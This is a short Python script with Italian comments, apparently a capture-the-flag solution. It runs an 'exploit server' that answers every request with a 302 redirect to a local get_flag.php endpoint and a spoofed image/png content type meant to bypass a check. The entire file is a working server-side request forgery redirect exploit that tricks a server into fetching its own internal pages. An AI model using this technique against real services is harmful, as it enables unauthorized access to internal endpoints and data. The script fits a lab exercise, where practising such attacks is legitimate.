from http.server import BaseHTTPRequestHandler, HTTPServer

# Creiamo una classe che gestisce le richieste in arrivo
class ExploitServer(BaseHTTPRequestHandler):
    
    # Questo metodo viene chiamato automaticamente quando il server riceve una richiesta GET
    def do_GET(self):
        print(f"[+] Ricevuta richiesta da: {self.client_address}")
        
        # Impostiamo lo status code HTTP. 
        # Quale status code indica un reindirizzamento
        self.send_response(302)
        
        # Impostiamo l'header 'Location' per dire al client dove deve andare
        self.send_header('Location', 'http://localhost/get_flag.php')
        
        # Header per bypassare il controllo
        self.send_header('Content-Type', 'image/png')
        
        # Chiudiamo gli header
        self.end_headers()
        
        print("[+] Risposta malevola inviata con successo!\n")

# Configurazione e avvio del server
if __name__ == "__main__":
    porta = 8000
    # In ascolto su tutte le interfacce (0.0.0.0) sulla porta specificata
    server = HTTPServer(('0.0.0.0', porta), ExploitServer)
    print(f"[*] Server in ascolto sulla porta {porta}...")
    
    try:
        # Mantiene il server in esecuzione all'infinito
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Chiusura del server.")
        server.server_close()